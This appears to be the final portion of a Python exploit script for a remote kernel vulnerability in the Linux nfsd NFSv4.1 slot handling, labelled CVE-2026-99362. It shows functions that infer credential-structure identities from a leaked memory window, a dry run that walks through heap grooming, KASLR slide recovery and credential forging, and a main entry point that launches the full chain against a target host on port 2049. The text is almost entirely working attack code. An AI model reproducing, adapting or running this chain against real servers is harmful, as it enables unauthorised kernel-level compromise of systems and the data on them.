        o = 0x19 + SLOT_STRIDE * j
        if o + C2.SLOT_SIZE > len(blob):
            break
        uid = d32(blob, o + C2.SL_CRED + C2.CR_UID)
        gid = d32(blob, o + C2.SL_CRED + C2.CR_GID)
        fl = d32(blob, o + C2.SL_CRED + C2.CR_FLAVOR)
        gi = q64(blob, o + C2.SL_CRED + C2.CR_GROUP_INFO)
        if uid is None or uid >= 0xFFFFFF00 or gid != 0 or fl not in (0, 1):
            break
        if not C2.canon(gi):
            break
        uids.append(uid)
    if not uids:
        return None, "no slot record visible"
    uid_base = min(uids)
    best = None
    for j in range(SLOTS_PER_PAGE):
        o = 0x19 + SLOT_STRIDE * j
        if o + C2.SLOT_SIZE > len(blob):
            break
        gi = q64(blob, o + C2.SL_CRED + C2.CR_GROUP_INFO)
        uid = d32(blob, o + C2.SL_CRED + C2.CR_UID)
        if not C2.canon(gi) or uid is None or uid < uid_base:
            continue
        idx = uid - uid_base
        for c in range(0, len(blob) - C64 + 1):
            usage, ng = struct.unpack_from("<iI", blob, c)
            if ng != NGIDS or not 1 <= usage <= 0xFFFF:
                continue
            gids = struct.unpack_from("<%dI" % NGIDS, blob, c + 8)
            if any(gids[k] != gids[0] + k for k in range(NGIDS)):
                continue
            gid_base = gids[0] - NGIDS * idx
            if gid_base < 0:
                continue
            key = (uid_base, gid_base)
            best = (best[0] + 1, key) if best and best[1] == key else (best or (0, key))
            if best[1] != key:
                continue
    if best is None:
        return None, "no 14-gid group_info visible (gid_base underivable)"
    uid_base, gid_base = best[1]
    return Ident("inferred", uid_base, gid_base), "inferred uid_base=%d gid_base=%d" \
        % (uid_base, gid_base)


def dry_run(path, base=None, slide=None, quiet=False, succ_off=None, arm_off=None):
    """Offline walkthrough of the window the chain needs.  Never touches a
    socket: with `path` it parses a saved 4096-byte window, without it, it
    builds the synthetic slot-page / next-page pair at `succ_off` (default
    ARM_OFF) and runs the same pipeline."""
    say = (lambda *a, **k: None) if quiet else print
    if path:
        blob, src = open(path, "rb").read(), path
        ident, why = infer_identity(blob)
        say("identity      : %s" % why)
        if ident is None:
            say("[!] cannot attribute the records to a session: refusing")
            return 2
    else:
        off = arm_off if arm_off is not None else (succ_off if succ_off is not None
                                                   else ARM_OFF_DEF)
        ident = make_ident(0)
        synth = synth_world(ident, succ_off=off)
        blob = synth.blob()
        base = synth.page + window_mod(off)
        src = "synthetic: slot page %#x, anchor %#x" % (synth.page, off)
    say("blob          : %s (%d B)" % (src, len(blob)))
    if len(blob) != NEXT_PAGE_LEN:
        say("[!] the window must be %d B, not %d" % (NEXT_PAGE_LEN, len(blob)))
        return 2
    geo = geometry(blob, [ident])
    say("geometry      : %d slot record(s) -> anchor %#x (%d records above) "
        "-> next page at blob+%#x (%d B visible), usable=%s"
        % (geo["n"], geo["succ_off"], geo["n"], geo["next_page_off"],
           geo["next_page_bytes"], geo["arm_ok"]))
    say("slot records  : %s" % [(r["idx"], hex(r["o"])) for r in geo["records"]][:8])
    an = analyse_window(blob, [ident])
    if not an["ok"]:
        say("window        : REJECTED (%s)" % an["why"])
        return 2
    say("window base   : %#x (%d agreeing vote(s) from %d record(s); next page "
        "at blob+%#x)" % (an["base"], an["votes"]["pairs"],
                          an["votes"]["records"], an["nxt"]))
    page_base = an["base"] - (an["base"] & 0xFFF) + 0x1000
    view = PageView(blob, an["nxt"], page_base, [ident])
    kinds = {}
    for k in range(len(view.raw) // C64):
        kinds[view.kind(k)] = kinds.get(view.kind(k), 0) + 1
    say("watched page  : %#x (%d B visible) %s" % (page_base, len(view.raw), kinds))
    for run in view.runs(3)[:4]:
        say("  3+ run      : chunks %s" % run[:6])
    tgt = pick_target(view, ident)
    if tgt is None:
        say("target        : none (no >=3 consecutive live group_infos of ours)")
        return 1
    say("target        : A=%#x S=%#x T=%#x (gid idx %s)"
        % (tgt["A"], tgt["S"], tgt["T"], tgt["gidx"]))
    ap = arm_plan("auto")
    say("arm plan      : mode=%s stores=%d fell_back=%s -> sl_status=%#010x "
        "replayable=%s" % (ap["mode"], len(ap["plan"]), ap["fell_back"],
                           ap["pred"]["status"] or 0, ap["pred"]["replayable"]))
    say("one-store     : sl_status=%#010x datalen=%s replayable=%s"
        % (ap["one_pred"]["status"] or 0, ap["one_pred"]["datalen"],
           ap["one_pred"]["replayable"]))
    sl = slide if slide is not None else vote_slide_strict(blob)[0]
    say("slide         : %s" % ("none -- the run aborts before any free (this "
                                "window has no core-text pointer)" if sl is None
                                else "%#x (pass 1)" % sl))
    say("free routes   : T,S -> own owner slot; A -> cr_principal forge")
    say("next          : P4 groom -> target -> P5 slide -> P6 land")
    return 0


def main(argv=None):
    ap = argparse.ArgumentParser(
        description="CVE-2026-99362 remote-only chain (nfsd NFSv4.1 slot OOB), "
                    "corrected design")
    ap.add_argument("host", nargs="?", help="nfsd host (omit for offline modes)")
    ap.add_argument("port", nargs="?", type=int, default=2049)
    ap.add_argument("--selftest", action="store_true", help="offline checks")
    ap.add_argument("--quiet", action="store_true", help="summarise --selftest")
    ap.add_argument("--dry-run", nargs="?", const="", metavar="BLOB",
                    help="offline walkthrough (synthetic, or a saved window)")
    ap.add_argument("--plan", action="store_true", help="print the RPC sequence")
    ap.add_argument("--params", action="store_true",
                    help="print every tunable with its provenance")
    ap.add_argument("--scenario", default="gi-groom", choices=sorted(SCENARIOS))
    ap.add_argument("--base", type=lambda s: int(s, 0))
    ap.add_argument("--slide", type=lambda s: int(s, 0))
    ap.add_argument("--succ-off", type=lambda s: int(s, 0))
    ap.add_argument("--no-trigger", action="store_true")
    ap.add_argument("--json", metavar="PATH")
    for name, default, _prov, _note in PARAM_SPEC:
        if name in ("groom", "no_trigger", "cmd", "export", "proof", "arm_off",
                    "arm_mode", "land_mode", "free_route", "park"):
            continue
        ap.add_argument("--" + name.replace("_", "-"), dest=name, type=type(default))
    ap.add_argument("--arm-off", dest="arm_off", type=lambda s: int(s, 0))
    ap.add_argument("--arm-mode", dest="arm_mode", choices=("auto", "one", "two"))
    ap.add_argument("--land-mode", dest="land_mode", choices=LAND_MODES)
    ap.add_argument("--free-route", dest="free_route", choices=("auto", "own", "forge"))
    a = ap.parse_args(argv)
    if a.selftest:
        return selftest(not a.quiet)
    if a.params:
        return print_params(_params(a))
    if a.plan:
        return print_plan(_params(a, SCENARIOS[a.scenario]))
    if a.dry_run is not None:
        return dry_run(a.dry_run or None, a.base, a.slide, arm_off=a.arm_off,
                       succ_off=a.succ_off)
    if not a.host:
        print(__doc__.strip())
        return 2
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:                                   # noqa: BLE001
        pass
    try:
        ch = Chain(_params(a))
    except OSError as exc:
        print("[!] cannot open the control transport to %s:%d: %s"
              % (a.host, a.port, exc))
        return 2
    rc = ch.run()
    if a.json:
        with open(a.json, "w") as fh:
            json.dump(ch.rd, fh, indent=1)
    return rc


def _params(a, extra=None):
    kw = dict(extra or {}, no_trigger=a.no_trigger)
    for name, _default, _prov, _note in PARAM_SPEC:
        if getattr(a, name, None) is not None:
            kw[name] = getattr(a, name)
    return make_params(a.host, a.port, **kw)


if __name__ == "__main__":
    sys.exit(main())
